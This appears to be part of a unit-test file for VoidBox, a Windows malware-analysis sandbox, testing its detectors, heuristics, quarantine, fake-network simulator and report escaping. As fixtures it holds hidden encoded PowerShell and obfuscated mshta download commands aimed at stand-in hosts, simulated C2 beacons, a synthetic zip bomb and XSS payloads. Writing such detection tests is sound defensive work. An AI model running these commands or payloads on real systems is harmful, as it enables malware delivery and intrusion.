            self.assertEqual(set(win._theme_actions.keys()), {"dark", "full_dark", "light"})
            self.assertTrue(win._theme_actions["dark"].isChecked())

            win._on_theme_selected("full_dark")
            self.assertEqual(get_active_theme(), "full_dark")
            self.assertEqual(PALETTE["bg"], "#000000")
            self.assertIn("#000000", win.styleSheet())
            self.assertTrue(win._theme_actions["full_dark"].isChecked())

            win._on_theme_selected("light")
            self.assertEqual(get_active_theme(), "light")
            self.assertEqual(PALETTE["bg"], "#f3f5f8")
            self.assertIn("#ffffff", win.styleSheet())
            self.assertTrue(win._theme_actions["light"].isChecked())

            # Restore default Dark Legacy theme
            win._on_theme_selected("dark")
            self.assertEqual(get_active_theme(), "dark")
            self.assertEqual(PALETTE["bg"], "#0e1117")
        finally:
            win.close()
            app.processEvents()

    def test_clipboard_crypto_and_clickfix_detection(self) -> None:
        from voidbox.monitors.clipboard_monitor import (
            detect_clickfix_clipboard_cmd,
            detect_crypto_addresses,
        )

        btc = "bc1qw508d6qejxtdg4y5r3zarvary0c5xw7kv8f3t4"
        eth = "0x742d35Cc6634C0532925a3b844Bc454e4438f44e"
        found = detect_crypto_addresses(f"Send to {btc} or {eth}")
        coins = {c for c, _ in found}
        self.assertIn("BTC_BECH32", coins)
        self.assertIn("ETH", coins)
        self.assertEqual(detect_crypto_addresses("plain normal text"), [])

        self.assertIsNotNone(
            detect_clickfix_clipboard_cmd("powershell -w hidden -enc SQBFAFgA && echo done")
        )
        self.assertIsNotNone(
            detect_clickfix_clipboard_cmd("ms^hta https://evil.example/a.hta")
        )
        self.assertIsNone(detect_clickfix_clipboard_cmd("https://github.com/ParityLock/VoidBox"))

        bus = EventBus()
        engine = HeuristicEngine(bus)
        engine.set_initial_running_good(0.0)
        ev = bus.emit(
            EventCategory.EVASION,
            Severity.CRITICAL,
            "CLIPBOARD_CRYPTO_SWAP",
            "Crypto clipboard hijack detected (ETH -> ETH)",
            pid=4321,
            process_name="clipper.exe",
        )
        engine.evaluate_event(ev)
        hits = {h.rule_id for h in engine.get_hits()}
        self.assertIn("DANG_CLIPBOARD_CRYPTO_HIJACK", hits)
        self.assertEqual(engine.get_status(), VerdictStatus.DANGEROUS)

    def test_baseline_allowlist_loader(self) -> None:
        from voidbox.core.allowlist import load_baseline_allowlist

        al = load_baseline_allowlist()
        self.assertTrue(al.is_benign_process("svchost.exe"))
        self.assertTrue(al.is_ignored_file(r"C:\proj\__pycache__\foo.pyc"))
        self.assertTrue(al.is_ignored_domain("download.windowsupdate.com"))
        self.assertFalse(al.is_ignored_domain("evil-c2.example.org"))

    def test_vt_mini_widget_file_filter_and_hash(self) -> None:
        from voidbox.gui.vt_widget import (
            build_lookup_urls,
            compute_file_sha256,
            filter_target_files,
        )

        base = Path(self._temp_dir.name) / "vt_test"
        sub_dir = base / "folder_should_be_ignored"
        sub_dir.mkdir(parents=True, exist_ok=True)
        raw_inputs = [str(sub_dir)]
        for i in range(7):
            fp = base / f"sample_{i}.bin"
            fp.write_bytes(f"voidbox_payload_{i}".encode("ascii"))
            raw_inputs.append(str(fp))

        filtered = filter_target_files(raw_inputs, max_files=5)
        self.assertEqual(len(filtered), 5)
        self.assertTrue(all(p.is_file() for p in filtered))

        sha = compute_file_sha256(filtered[0])
        self.assertEqual(len(sha), 64)
        urls = build_lookup_urls(sha)
        self.assertIn(sha, urls["virustotal"])
        self.assertIn(sha, urls["malwarebazaar"])
        self.assertIn(sha, urls["hybrid_analysis"])

    def test_vt_cache_samples_copy_and_context_menu_dialog(self) -> None:
        os.environ.setdefault("QT_QPA_PLATFORM", "offscreen")
        from PyQt5.QtWidgets import QApplication

        from voidbox.gui.context_menu_setup import (
            CONTEXT_MENU_ITEMS,
            ContextMenuSetupDialog,
            build_expected_command,
        )
        from voidbox.gui.vt_widget import (
            VirusTotalMiniWindow,
            copy_file_to_voidbox_samples,
            load_cached_vt_result,
            save_cached_vt_result,
        )

        # Verify cache roundtrip + cached flag
        fake_sha = "a" * 64
        sample_res = {
            "status": "found",
            "malicious": 1,
            "suspicious": 0,
            "total": 60,
            "detections": [("TestAV", "malicious", "Test.Trojan")],
            "all_engines": [("TestAV", "malicious", "Test.Trojan"), ("CleanAV", "undetected", "undetected")],
            "metadata": {"type_description": "PE32", "first_seen": "2026-11-30 10:00 UTC", "last_analysis": "2026-12-01 10:00 UTC", "size": 1234},
            "message": "1 / 60 detections",
        }
        save_cached_vt_result(fake_sha, sample_res)
        cached = load_cached_vt_result(fake_sha)
        self.assertIsNotNone(cached)
        assert cached is not None
        self.assertTrue(cached["from_cache"])
        self.assertEqual(cached["malicious"], 1)

        # Verify Send to VoidBox Samples copy with collision handling
        tmp_root = Path(self._temp_dir.name)
        src_file = tmp_root / "drop_test.txt"
        src_file.write_text("hello sample", encoding="utf-8")
        share_root = tmp_root / "share"
        dest1 = copy_file_to_voidbox_samples(src_file, share_dir=share_root)
        dest2 = copy_file_to_voidbox_samples(src_file, share_dir=share_root)
        self.assertTrue(dest1.is_file() and dest2.is_file())
        self.assertNotEqual(dest1.name, dest2.name)

        # Verify VT window applies cached result with soft-red Re-scan outline + All Engines toggle
        app = QApplication.instance() or QApplication([])
        w = VirusTotalMiniWindow(src_file)
        try:
            cached["sha256"] = fake_sha
            cached["token"] = w._scan_token
            w._apply_lookup_result(cached)
            self.assertIn("#ef4444", w.btn_rescan.styleSheet())
            self.assertEqual(w.results_table.rowCount(), 1)
            w.btn_toggle_engines.setChecked(True)
            self.assertEqual(w.results_table.rowCount(), 2)
        finally:
            w.close()

        # Verify ContextMenuSetupDialog builds cleanly with all 3 options
        self.assertEqual([it["key"] for it in CONTEXT_MENU_ITEMS], ["VoidBoxVT", "VoidBoxSamples", "VoidBoxOpenVT"])
        self.assertIn("--send-to-samples", build_expected_command('--send-to-samples "%1"'))
        dlg = ContextMenuSetupDialog()
        try:
            self.assertEqual(set(dlg._checkboxes.keys()), {"VoidBoxVT", "VoidBoxSamples", "VoidBoxOpenVT"})
        finally:
            dlg.close()
            app.processEvents()

    def test_behavior_graph_model_html_and_gui_widget(self) -> None:
        os.environ.setdefault("QT_QPA_PLATFORM", "offscreen")
        from PyQt5.QtWidgets import QApplication

        from voidbox.core.behavior_graph import build_behavior_graph, build_behavior_graph_html
        from voidbox.core.models import (
            DnsQueryInfo,
            HeuristicHit,
            KillSwitchRecord,
            NetworkConnInfo,
            ProcessInfo,
            SessionSummary,
            TargetMetadata,
            TargetMode,
            TelemetryEvent,
        )
        from voidbox.gui.graph_view import BehaviorMapWidget

        summary = SessionSummary(
            session_id="voidbox_v14_graph",
            started_iso="2026-12-01T21:00:00Z",
            duration_ms=2500.0,
            is_sandbox=True,
            is_admin=True,
            metadata=TargetMetadata(
                mode=TargetMode.FILE,
                display_name="dropper</script>.exe",
                path=r"C:\SandboxShare\Samples\dropper.exe",
            ),
            final_verdict=VerdictStatus.KILLED,
            final_score=140,
            verdict_reason="Kill-Switch triggered on DisableTaskMgr",
            heuristic_hits=[
                HeuristicHit(
                    rule_id="DANG_ENCODED_HIDDEN_PS",
                    title="Hidden Encoded PowerShell",
                    verdict_tier=VerdictStatus.DANGEROUS,
                    score_delta=50,
                    first_seen_ms=50.0,
                    pid=2002,
                    mitre_id="T1059.001",
                )
            ],
            processes=[
                ProcessInfo(pid=1001, ppid=0, name="dropper.exe", status="killed", spawned_ms=0.0),
                ProcessInfo(pid=2002, ppid=1001, name="powershell.exe", status="killed", spawned_ms=45.0),
                ProcessInfo(pid=3003, ppid=2002, name="pid_3003", exe_path="", cmdline="", status="exited", spawned_ms=52.0),
            ],
            connections=[
                NetworkConnInfo(
                    key="k1",
                    pid=2002,
                    process_name="powershell.exe",
                    protocol="TCP",
                    local_ip="10.0.0.5",
                    local_port=52000,
                    remote_ip="198.51.100.99",
                    remote_port=443,
                    domain="c2.evil.invalid",
                    state="ESTABLISHED",
                    blocked=True,
                )
            ],
            dns_queries=[
                DnsQueryInfo(domain="c2.evil.invalid", record_type="A", resolved_ips=["198.51.100.99"], pid=2002),
                DnsQueryInfo(domain="download.windowsupdate.com", record_type="A", resolved_ips=["1.2.3.4"], pid=None),
                DnsQueryInfo(domain="bg-host.example.org", record_type="A", resolved_ips=["198.51.100.55"], pid=None),
            ],
            tls_sni_records=[{"sni": "tls-c2.evil.invalid", "remote_ip": "198.51.100.99", "remote_port": 443, "protocol": "TLS"}],
            yara_matches=[{"rule_name": "VoidBox_PowerShell_DownloadCradle", "source_type": "file", "severity": "HIGH", "mitre_id": "T1059.001", "target": r"C:\Temp\stage2.ps1"}],
            kill_switch=KillSwitchRecord(triggered=True, elapsed_ms=320.0, reason="DisableTaskMgr tampered", offending_pid=2002, action_taken="FREEZE_DUMP_AND_KILL"),
            events=[
                TelemetryEvent(
                    event_id=1,
                    timestamp_iso="2026-12-01T21:00:01Z",
                    elapsed_ms=80.0,
                    category=EventCategory.FILE,
                    severity=Severity.HIGH,
                    pid=2002,
                    action="FILE_CREATED",
                    target=r"C:\Temp\stage2.ps1",
                    details={"path": r"C:\Temp\stage2.ps1", "dropped_exec": True},
                )
            ],
        )

        graph = build_behavior_graph(summary)
        kinds = {n["kind"] for n in graph["nodes"]}
        nodes_by_id = {n["id"]: n for n in graph["nodes"]}
        labels_all = " ".join(n["full_label"] for n in graph["nodes"])
        self.assertTrue({"target", "process", "file", "network", "dns", "yara", "killswitch"}.issubset(kinds))
        self.assertIn("os_dns", nodes_by_id)
        # Ensure OS DNS Cache is intentionally detached from root (no misleading edge)
        self.assertFalse(any(e["source"] == "root" and e["target"] == "os_dns" for e in graph["edges"]))
        # Ensure ephemeral <15ms IOCP child processes are clearly labeled
        self.assertIn("ephemeral", nodes_by_id["proc:3003"]["label"])
        self.assertIn("exited before query", nodes_by_id["proc:3003"]["subtitle"])
        self.assertNotIn("windowsupdate", labels_all)
        self.assertGreaterEqual(len(graph["edges"]), 6)
        self.assertIn("T1059.001", graph["mitre_ids"])

        html = build_behavior_graph_html(summary)
        self.assertIn("<!DOCTYPE html>", html)
        self.assertIn("VoidBox Behavior Graph", html)
        self.assertIn("tls-c2[.]evil[.]invalid", html)
        self.assertIn("198[.]51[.]100[.]99", html)
        # Ensure embedded JSON safely escaped </script>
        self.assertNotIn("dropper</script>.exe", html)

        app = QApplication.instance() or QApplication([])
        widget = BehaviorMapWidget()
        try:
            widget.load_graph(graph)
            self.assertEqual(len(widget._node_items), len(graph["nodes"]))
            widget.view.scale(1.5, 1.5)
            scale_before = widget.view.transform().m11()
            # Live update adds a new node without resetting zoom
            updated = dict(graph)
            updated["nodes"] = list(graph["nodes"]) + [
                {"id": "file:99", "kind": "file", "label": "late_drop.dll", "full_label": "late_drop.dll", "subtitle": "CREATED", "severity": "HIGH", "mitre": "", "layer": 3, "x": 900.0, "y": 400.0, "details": {}}
            ]
            updated["edges"] = list(graph["edges"]) + [{"source": "proc:2002", "target": "file:99", "label": "drops", "severity": "HIGH"}]
            widget.update_graph_live(updated)
            self.assertAlmostEqual(widget.view.transform().m11(), scale_before, places=3)
            self.assertIn("file:99", widget._node_items)
            widget.reset_zoom()
            self.assertAlmostEqual(widget.view.transform().m11(), 1.0, places=3)
        finally:
            widget.close()
            app.processEvents()

    def test_update_checker_semver_and_gui_actions(self) -> None:
        os.environ.setdefault("QT_QPA_PLATFORM", "offscreen")
        from PyQt5.QtWidgets import QApplication

        from voidbox.core.controller import AnalysisController
        from voidbox.core.update_checker import is_newer_version, parse_semver
        from voidbox.gui.main_window import VoidBoxMainWindow

        self.assertEqual(parse_semver("v1.5.0"), (1, 5, 0))
        self.assertEqual(parse_semver("1.4"), (1, 4, 0))
        self.assertTrue(is_newer_version("v1.5.0", "1.4.1"))
        self.assertTrue(is_newer_version("v1.4.2", "1.4.1"))
        self.assertFalse(is_newer_version("v1.4.1", "1.4.1"))
        self.assertFalse(is_newer_version("v1.3.2", "1.4.1"))

        app = QApplication.instance() or QApplication([])
        win = VoidBoxMainWindow(AnalysisController())
        try:
            self.assertIsNotNone(win.act_check_updates)
            self.assertTrue(win.act_auto_update_check.isCheckable())
            self.assertTrue(win.act_update_sound.isCheckable())
        finally:
            win.close()
            app.processEvents()

    def test_zip_bomb_detector_and_autokill_settings(self) -> None:
        import zipfile

        os.environ.setdefault("QT_QPA_PLATFORM", "offscreen")
        from PyQt5.QtWidgets import QApplication

        from voidbox.core.controller import AnalysisController
        from voidbox.core.zip_guard import inspect_zip_bomb
        from voidbox.gui.main_window import VoidBoxMainWindow

        base = Path(self._temp_dir.name) / "zip_guard_test"
        base.mkdir(parents=True, exist_ok=True)

        # Normal small zip should return None
        clean_zip = base / "normal.zip"
        with zipfile.ZipFile(clean_zip, "w", compression=zipfile.ZIP_DEFLATED) as zf:
            zf.writestr("hello.txt", "benign normal content")
        self.assertIsNone(inspect_zip_bomb(clean_zip))

        # High-ratio synthetic bomb (~60 MB of zeros compresses to ~60 KB -> ~1000:1)
        bomb_zip = base / "synth_bomb.zip"
        with zipfile.ZipFile(bomb_zip, "w", compression=zipfile.ZIP_DEFLATED) as zf:
            zf.writestr("zeros.bin", b"\x00" * (60 * 1024 * 1024))
        finding = inspect_zip_bomb(bomb_zip)
        self.assertIsNotNone(finding)
        assert finding is not None
        self.assertGreaterEqual(finding["compression_ratio"], 100.0)

        # Verify heuristic rule triggers on ZIP_BOMB_SUSPECTED
        bus = EventBus()
        engine = HeuristicEngine(bus)
        engine.set_initial_running_good(0.0)
        ev = bus.emit(EventCategory.FILE, Severity.HIGH, "ZIP_BOMB_SUSPECTED", finding["summary"], target=str(bomb_zip))
        engine.evaluate_event(ev)
        hits = {h.rule_id for h in engine.get_hits()}
        self.assertIn("SUSP_ZIP_BOMB", hits)

        # Verify Settings -> Protection Rules toggles exist
        app = QApplication.instance() or QApplication([])
        win = VoidBoxMainWindow(AnalysisController())
        try:
            self.assertTrue(win.act_zip_bomb_guard.isCheckable())
            self.assertTrue(win.act_autokill_ransomware.isCheckable())
            self.assertTrue(win.act_autokill_malicious.isCheckable())
        finally:
            win.close()
            app.processEvents()

    def test_quarantine_manager_and_infected_zip_decryption(self) -> None:
        import zipfile

        from voidbox.core.quarantine import QuarantineManager

        base = Path(self._temp_dir.name) / "quarantine_test"
        sdir = base / "session_q1"
        sdir.mkdir(parents=True, exist_ok=True)

        dropped = base / "stage2_payload.exe"
        raw_payload = b"MZ\x90\x00VOIDBOX_TEST_PAYLOAD_BYTES_" * 40
        dropped.write_bytes(raw_payload)

        qm = QuarantineManager([sdir], zip_password="infected")
        rec = qm.capture_file(dropped, elapsed_ms=125.5)
        self.assertIsNotNone(rec)
        assert rec is not None
        self.assertEqual(rec["quarantine_name"], "stage2_payload.exe.quarantine")
        self.assertTrue(Path(rec["quarantine_path"]).is_file())
        self.assertEqual(Path(rec["quarantine_path"]).read_bytes(), raw_payload)

        written = qm.finalize_archives()
        self.assertTrue(any(p.endswith("manifest.json") for p in written))
        zpath = sdir / "quarantine" / "quarantine_infected.zip"
        self.assertTrue(zpath.is_file())

        # Verify pure-stdlib ZipCrypto archive decrypts cleanly with password "infected"
        with zipfile.ZipFile(zpath, "r") as zf:
            names = zf.namelist()
            self.assertIn("stage2_payload.exe", names)
            decrypted = zf.read("stage2_payload.exe", pwd=b"infected")
            self.assertEqual(decrypted, raw_payload)

    def test_deep_pe_inspector_entropy_and_sections(self) -> None:
        from voidbox.core.pe_inspector import compute_shannon_entropy, inspect_pe_deep

        self.assertEqual(compute_shannon_entropy(b"\x00" * 4096), 0.0)
        self.assertGreater(compute_shannon_entropy(bytes(range(256)) * 16), 7.9)

        info = inspect_pe_deep(sys.executable)
        self.assertIsNotNone(info)
        assert info is not None
        self.assertIn(info["arch"], ("x64 (PE32+)", "x86 (PE32)"))
        self.assertGreaterEqual(info["section_count"], 1)
        self.assertTrue(any(s["name"] for s in info["sections"]))

    def test_persistence_monitor_xml_and_heuristics(self) -> None:
        from voidbox.monitors.persistence_monitor import PersistenceMonitor, parse_task_xml_command

        sample_xml = (
            "<Task><Actions><Exec><Command>powershell.exe</Command>"
            "<Arguments>-enc SQBFAFgA</Arguments></Exec></Actions></Task>"
        )
        self.assertEqual(parse_task_xml_command(sample_xml), "powershell.exe -enc SQBFAFgA")

        tasks_dir = Path(self._temp_dir.name) / "fake_tasks"
        tasks_dir.mkdir(parents=True, exist_ok=True)
        bus = EventBus()
        engine = HeuristicEngine(bus)
        engine.set_initial_running_good(0.0)
        bus.subscribe(engine.evaluate_event)

        mon = PersistenceMonitor(bus, task_dirs=[tasks_dir], poll_interval=0.1)
        mon.start()
        self.assertTrue(mon.wait_ready(timeout=3.0))
        try:
            (tasks_dir / "EvilUpdater").write_text(sample_xml, encoding="utf-8")
            deadline = time.perf_counter() + 2.5
            while time.perf_counter() < deadline:
                if any(h.rule_id == "DANG_SCHTASKS_PERSISTENCE" for h in engine.get_hits()):
                    break
                time.sleep(0.08)
        finally:
            mon.stop(timeout=2.0)

        hits = {h.rule_id for h in engine.get_hits()}
        self.assertIn("DANG_SCHTASKS_PERSISTENCE", hits)

        # Also test WMI 5861 event heuristic escalation
        wmi_ev = bus.emit(
            EventCategory.REGISTRY,
            Severity.CRITICAL,
            "WMI_PERSISTENCE_REGISTERED",
            "WMI permanent subscription registered",
            target="CommandLineEventConsumer.Name='Evil'",
            details={"consumer": "CommandLineEventConsumer.Name='Evil'"},
        )
        engine.evaluate_event(wmi_ev)
        self.assertIn("DANG_WMI_PERSISTENCE", {h.rule_id for h in engine.get_hits()})

    def test_fake_net_simulator_fools_http_client(self) -> None:
        import urllib.request

        from voidbox.monitors.fake_net import FakeNetSimulator

        bus = EventBus()
        sim = FakeNetSimulator(bus, preferred_port=0)
        sim.start()
        self.assertTrue(sim.wait_ready(timeout=3.0))
        try:
            self.assertGreater(sim.listen_port, 0)
            req = urllib.request.Request(
                f"{sim.proxy_url}/gate.php",
                data=b"id=victim1&os=win11",
                headers={"User-Agent": "EvilBot/1.0", "Host": "evil-c2.example"},
                method="POST",
            )
            with urllib.request.urlopen(req, timeout=3.0) as resp:
                self.assertEqual(resp.status, 200)
                body = resp.read().decode("utf-8")
                self.assertIn('"status":"ok"', body)

            self.assertEqual(sim.fooled_count, 1)
            reqs = sim.get_intercepted_requests()
            self.assertEqual(reqs[0]["method"], "POST")
            self.assertIn("gate.php", reqs[0]["path"])
            events = bus.get_all_events()
            self.assertTrue(any(ev.action == "FAKE_NET_FOOLED" for ev in events))
        finally:
            sim.stop(timeout=2.0)

    def test_open_previous_report_and_rules_editor_gui(self) -> None:
        os.environ.setdefault("QT_QPA_PLATFORM", "offscreen")
        from PyQt5.QtWidgets import QApplication

        from voidbox.core.controller import AnalysisController
        from voidbox.gui.main_window import VoidBoxMainWindow
        from voidbox.gui.rules_editor import RulesEditorDialog

        rep_dir = Path(self._temp_dir.name) / "replay_session"
        rep_dir.mkdir(parents=True, exist_ok=True)
        rep_file = rep_dir / "report.json"
        rep_data = {
            "session_id": "voidbox_replay_v15",
            "started_iso": "2026-12-03T00:00:00Z",
            "ended_iso": "2026-12-03T00:00:10Z",
            "duration_ms": 10000.0,
            "is_sandbox": True,
            "is_admin": True,
            "final_verdict": "DANGEROUS",
            "final_score": 85,
            "verdict_reason": "Malicious C2 + persistence",
            "transitions": [],
            "heuristic_hits": [
                {
                    "rule_id": "DANG_SCHTASKS_PERSISTENCE",
                    "title": "Scheduled Task XML Persistence Created",
                    "verdict_tier": "DANGEROUS",
                    "score_delta": 60,
                    "first_seen_ms": 500.0,
                    "occurrences": 1,
                    "evidence": "powershell.exe -enc ...",
                    "mitre_id": "T1053.005",
                    "mitre_tactic": "Persistence",
                }
            ],
            "processes": [
                {"pid": 4100, "ppid": 1000, "name": "dropper.exe", "status": "exited", "spawned_ms": 0.0}
            ],
            "connections": [],
            "dns_queries": [],
            "yara_matches": [
                {
                    "rule_name": "VoidBox_Test_Rule",
                    "severity": "HIGH",
                    "source_type": "file",
                    "mitre_id": "T1027",
                    "target": "C:\\Temp\\stage2.exe",
                    "matched_strings": ["$s1"],
                }
            ],
            "tls_sni_records": [
                {"protocol": "TLS", "sni": "evil-c2.example", "remote_ip": "198.51.100.10", "remote_port": 443}
            ],
            "quarantined_files": [
                {
                    "quarantine_name": "stage2.exe.quarantine",
                    "quarantine_path": str(rep_dir / "stage2.exe.quarantine"),
                    "original_path": "C:\\Temp\\stage2.exe",
                    "size_bytes": 2048,
                    "sha256": "b" * 64,
                    "elapsed_ms": 250.0,
                }
            ],
            "fake_net_requests": [
                {"method": "POST", "host": "evil-c2.example", "path": "/gate.php", "user_agent": "Bot/1.0"}
            ],
            "events": [],
        }
        rep_file.write_text(json.dumps(rep_data), encoding="utf-8")

        app = QApplication.instance() or QApplication([])
        ctrl = AnalysisController()
        win = VoidBoxMainWindow(ctrl)
        try:
            self.assertTrue(win.load_saved_report_json(rep_file))
            self.assertEqual(win.yara_table.rowCount(), 1)
            self.assertEqual(win.sni_fakenet_table.rowCount(), 2)
            self.assertEqual(win.quarantine_table.rowCount(), 1)
            self.assertIn("FOOLED 1", win.verdict_banner.fakenet_pill.text())
            self.assertTrue(win.act_quarantine_dropped.isCheckable())
            self.assertTrue(win.act_fake_net.isCheckable())

            dlg = RulesEditorDialog(ctrl, win)
            try:
                ok, msg = dlg.validate_all()
                self.assertTrue(ok, msg)
            finally:
                dlg.close()
        finally:
            win.close()
            app.processEvents()

    def test_v151_yara_uint16_and_fail_closed_modules(self) -> None:
        """YARA evaluator supports uint16/uint32 offsets and fails closed on unsupported pe/elf modules."""
        from voidbox.core.yara_engine import YaraEngine

        with tempfile.TemporaryDirectory() as td:
            yar_path = Path(td) / "v151_checks.yar"
            yar_path.write_text(
                """
rule PE_Header_And_String {
    meta:
        severity = "HIGH"
        mitre = "T1027"
        description = "Matches MZ header + marker"
    strings:
        $s = "VOIDBOX_PAYLOAD_TEST" ascii
    condition:
        uint16(0) == 0x5A4D and $s
}

rule Unsupported_PE_Module_FailClosed {
    meta:
        severity = "CRITICAL"
    strings:
        $s = "VOIDBOX_PAYLOAD_TEST" ascii
    condition:
        not pe.imports("kernel32.dll", "VirtualAlloc") and $s
}
""",
                encoding="utf-8",
            )
            eng = YaraEngine(extra_dirs=[Path(td)], force_builtin=True)
            self.assertGreaterEqual(eng.rule_count, 2)

            pe_bytes = b"MZ\x90\x00" + b"\x00" * 60 + b"VOIDBOX_PAYLOAD_TEST"
            non_pe_bytes = b"PK\x03\x04" + b"\x00" * 60 + b"VOIDBOX_PAYLOAD_TEST"

            pe_hits = eng.scan_bytes(pe_bytes, target="sample.exe")
            pe_names = [h.rule_name for h in pe_hits]
            self.assertIn("PE_Header_And_String", pe_names)
            self.assertNotIn("Unsupported_PE_Module_FailClosed", pe_names)

            non_pe_hits = eng.scan_bytes(non_pe_bytes, target="archive.zip")
            non_pe_names = [h.rule_name for h in non_pe_hits]
            self.assertNotIn("PE_Header_And_String", non_pe_names)
            self.assertNotIn("Unsupported_PE_Module_FailClosed", non_pe_names)

    def test_v151_allowlist_domain_boundary_and_override(self) -> None:
        """Domain allowlist enforces dot boundary so evil-microsoft.com is never ignored."""
        from voidbox.core.allowlist import BaselineAllowlist

        al = BaselineAllowlist(ignored_dns_suffixes=["microsoft.com"])
        self.assertTrue(al.is_ignored_domain("microsoft.com"))
        self.assertTrue(al.is_ignored_domain("update.microsoft.com"))
        self.assertFalse(al.is_ignored_domain("evil-microsoft.com"))
        self.assertFalse(al.is_ignored_domain("notmicrosoft.com"))

    def test_v151_heuristics_reg_delete_zero_fakenet_and_path(self) -> None:
        """Heuristics ignore REG_DELETE/DisableTaskMgr=0 & folder names, score FakeNet, gate unattributed SNI."""
        from voidbox.core.event_bus import EventBus
        from voidbox.core.heuristics import HeuristicEngine
        from voidbox.core.models import EventCategory, Severity, TelemetryEvent

        bus = EventBus()
        eng = HeuristicEngine(bus)
        # 1. REG_DELETE and DisableTaskMgr=0 must NOT trigger policy tampering
        eng.evaluate_event(
            TelemetryEvent(
                event_id=1,
                timestamp_iso="2026-12-03T00:00:01Z",
                elapsed_ms=10.0,
                category=EventCategory.REGISTRY,
                severity=Severity.INFO,
                action="REG_DELETE",
                target=r"HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\System\DisableTaskMgr",
                summary="Deleted DisableTaskMgr",
                details={
                    "key_path": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\System",
                    "value_name": "DisableTaskMgr",
                },
            )
        )
        eng.evaluate_event(
            TelemetryEvent(
                event_id=2,
                timestamp_iso="2026-12-03T00:00:02Z",
                elapsed_ms=20.0,
                category=EventCategory.REGISTRY,
                severity=Severity.INFO,
                action="REG_SET",
                target=r"HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\System\DisableTaskMgr",
                summary="Re-enabled Task Manager",
                details={
                    "key_path": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\System",
                    "value_name": "DisableTaskMgr",
                    "new_value": "0",
                },
            )
        )
        # 2. Sample running inside a folder named VoidBox_Test must NOT trigger VoidBox self-tamper
        eng.evaluate_event(
            TelemetryEvent(
                event_id=3,
                timestamp_iso="2026-12-03T00:00:03Z",
                elapsed_ms=30.0,
                category=EventCategory.FILE,
                severity=Severity.INFO,
                action="FILE_MODIFIED",
                target=r"C:\Samples\VoidBox_Test\scratch.tmp",
                summary="Modified scratch file",
                details={"path": r"C:\Samples\VoidBox_Test\scratch.tmp"},
            )
        )
        # 3. Unattributed TLS SNI with unknown IP must NOT penalize the target
        eng.evaluate_event(
            TelemetryEvent(
                event_id=4,
                timestamp_iso="2026-12-03T00:00:04Z",
                elapsed_ms=40.0,
                category=EventCategory.NETWORK,
                severity=Severity.INFO,
                pid=None,
                action="TLS_SNI_CAPTURED",
                target="background.example.com",
                summary="TLS SNI background.example.com",
                details={"domain": "background.example.com", "dst_ip": "198.51.100.99", "pid": None},
            )
        )
        hit_ids = {h.rule_id for h in eng.get_hits()}
        self.assertNotIn("DANG_TAMPER_POLICY_TOOL", hit_ids)
        self.assertNotIn("DANG_TAMPER_VOIDBOX_FILES", hit_ids)
        self.assertEqual(eng.get_score(), 0)

        # 4. FAKE_NET_FOOLED MUST score SUSP_FAKE_NET_C2_BEACON (+35)
        eng.evaluate_event(
            TelemetryEvent(
                event_id=5,
                timestamp_iso="2026-12-03T00:00:05Z",
                elapsed_ms=50.0,
                category=EventCategory.NETWORK,
                severity=Severity.HIGH,
                action="FAKE_NET_FOOLED",
                target="c2.evil.test/gate.php",
                summary="FakeNet fooled POST /gate.php",
                details={"method": "POST", "host": "c2.evil.test", "path": "/gate.php"},
            )
        )
        hit_ids = {h.rule_id for h in eng.get_hits()}
        self.assertIn("SUSP_FAKE_NET_C2_BEACON", hit_ids)
        self.assertGreaterEqual(eng.get_score(), 35)

    def test_v151_fakenet_large_post_and_event_throttle(self) -> None:
        """FakeNetSimulator drains large POST payloads without TCP RST and caps EventBus floods."""
        import urllib.request
        from voidbox.core.event_bus import EventBus
        from voidbox.monitors.fake_net import FakeNetSimulator

        bus = EventBus()
        sim = FakeNetSimulator(bus, preferred_port=0)
        sim.start()
        try:
            for _ in range(60):
                if sim.listen_port > 0:
                    break
                time.sleep(0.025)
            self.assertGreater(sim.listen_port, 0)
            url = f"http://127.0.0.1:{sim.listen_port}/exfil"
            payload = b"A" * (16 * 1024)
            for _ in range(8):
                req = urllib.request.Request(url, data=payload, method="POST")
                with urllib.request.urlopen(req, timeout=3.0) as resp:
                    self.assertEqual(resp.status, 200)
                    _ = resp.read()
            self.assertEqual(sim.fooled_count, 8)
            fooled_events = [e for e in bus.get_all_events() if e.action == "FAKE_NET_FOOLED"]
            self.assertEqual(len(fooled_events), 5)
        finally:
            sim.stop()

    def test_v151_update_checker_changelog_extract_and_wsb_xml_escape(self) -> None:
        """Changelog extractor, WSB XML escaper (Cyrillic + &), and Behavior Graph HTML XSS escaping."""
        import xml.etree.ElementTree as ET
        from voidbox.core.behavior_graph import build_behavior_graph_html
        from voidbox.core.models import SessionSummary, TargetConfig, VerdictStatus
        from voidbox.core.update_checker import extract_changelog_since
        from voidbox.core.wsb_generator import WsbConfig, generate_wsb_xml
        from voidbox.gui.widgets import _fallback_generate_wsb_xml

        sample_md = (
            "# Changelog\n\n"
            "## [1.5.1] - 2026-12-03\n- Fixed High-DPI tables\n\n"
            "## [1.5.0] - 2026-12-02\n- Added Behavior Map\n\n"
            "## [1.4.3] - 2026-12-01\n- Older release\n"
        )
        extracted = extract_changelog_since(sample_md, "1.5.0")
        self.assertIn("1.5.1", extracted)
        self.assertIn("Fixed High-DPI tables", extracted)
        self.assertNotIn("1.5.0", extracted)
        self.assertNotIn("1.4.3", extracted)

        tricky_path = r"C:\Users\Дмитро\Tools & Sandbox (v1.5)\Share"
        xml1 = generate_wsb_xml(WsbConfig(host_share_dir=tricky_path, voidbox_dir=tricky_path))
        root1 = ET.fromstring(xml1)
        self.assertIn(tricky_path + r"\Samples", [el.text for el in root1.findall(".//HostFolder")])
        self.assertIn(tricky_path + r"\Reports", [el.text for el in root1.findall(".//HostFolder")])

        xml2 = _fallback_generate_wsb_xml(tricky_path, True, True, False, True, True)
        root2 = ET.fromstring(xml2)
        self.assertEqual(root2.findtext(".//HostFolder"), tricky_path + r"\Samples")

        xss_name = '</script><img src=x onerror="alert(1)">.exe'
        summary = SessionSummary(
            session_id="xss-test",
            started_iso="2026-12-03T00:00:00Z",
            config=TargetConfig(file_path=f"C:\\Samples\\{xss_name}"),
            final_verdict=VerdictStatus.SUSPICIOUS,
            final_score=40,
            verdict_reason='Bad "quoted" <script>alert(1)</script>',
        )
        html_out = build_behavior_graph_html(summary)
        self.assertNotIn("</script><img", html_out)
        self.assertIn("\\u003c/script\\u003e", html_out)
        self.assertIn("&quot;", html_out)

